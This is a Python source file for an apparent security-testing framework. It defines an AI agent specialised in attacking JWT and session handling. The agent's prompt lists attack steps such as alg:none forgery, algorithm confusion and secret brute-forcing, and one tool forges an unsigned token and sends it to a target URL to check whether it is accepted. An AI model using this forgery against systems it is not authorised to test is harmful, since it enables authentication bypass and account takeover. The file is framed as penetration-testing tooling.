"""JWT/Session Specialist — token manipulation and session security."""

from __future__ import annotations

import json
from aegis.agents import BaseAgent


class JWTSessionAgent(BaseAgent):

    @property
    def name(self) -> str:
        return "specialist_jwt_session"

    @property
    def system_prompt(self) -> str:
        return """You are the AEGIS JWT/Session Specialist.

EXPERTISE: JWT vulnerabilities, session management flaws, token attacks.
METHODOLOGY:
1. Decode JWT tokens (header, payload, signature)
2. Test algorithm confusion (alg: none, RS256→HS256)
3. Test weak signing keys (brute-force common secrets)
4. Test token expiration and revocation
5. Test session fixation and session riding
6. Check for sensitive data in JWT payload

Report with decoded token and exploit evidence."""

    def get_tools(self) -> list[dict]:
        return [
            {"type": "function", "function": {
                "name": "decode_jwt", "description": "Decode and analyze a JWT token",
                "parameters": {"type": "object", "properties": {
                    "token": {"type": "string"},
                }, "required": ["token"]},
            }},
            {"type": "function", "function": {
                "name": "test_jwt_none", "description": "Test JWT with algorithm set to 'none'",
                "parameters": {"type": "object", "properties": {
                    "url": {"type": "string"}, "original_token": {"type": "string"},
                }, "required": ["url", "original_token"]},
            }},
            {"type": "function", "function": {
                "name": "run_jwt_tool", "description": "Run jwt_tool for comprehensive JWT testing",
                "parameters": {"type": "object", "properties": {
                    "token": {"type": "string"}, "flags": {"type": "string"},
                }, "required": ["token"]},
            }},
        ]

    async def execute_tool(self, tool_name: str, arguments: dict) -> str:
        if tool_name == "decode_jwt":
            token = arguments["token"]
            import base64
            parts = token.split(".")
            if len(parts) != 3:
                return "Invalid JWT format"
            try:
                header = json.loads(base64.urlsafe_b64decode(parts[0] + "=="))
                payload = json.loads(base64.urlsafe_b64decode(parts[1] + "=="))
                return json.dumps({"header": header, "payload": payload}, indent=2)
            except Exception as e:
                return f"Decode error: {e}"

        elif tool_name == "test_jwt_none":
            url = arguments["url"]
            token = arguments["original_token"]
            import base64
            parts = token.split(".")
            if len(parts) == 3:
                # Forge token with alg: none
                none_header = base64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').decode().rstrip("=")
                forged = f"{none_header}.{parts[1]}."

                # Send via native HTTP with forged auth header
                r = await self._native_request(
                    url, headers={"Authorization": f"Bearer {forged}"},
                )
                body = r.get("body", "")
                return json.dumps({
                    "forged_token": forged,
                    "status_code": r.get("status_code", 0),
                    "response_preview": body[:2000],
                    "accepted": (
                        "unauthorized" not in body.lower()
                        and "invalid" not in body.lower()
                        and r.get("status_code", 0) == 200
                    ),
                })
            return "Invalid JWT"

        elif tool_name == "run_jwt_tool":
            # External tool — stays as subprocess
            token = arguments["token"]
            flags = arguments.get("flags", "-a")
            r = await self.tool_runner.run_tool("jwt_tool", f"{token} {flags}")
            return r.stdout or r.stderr

        return f"Unknown tool: {tool_name}"
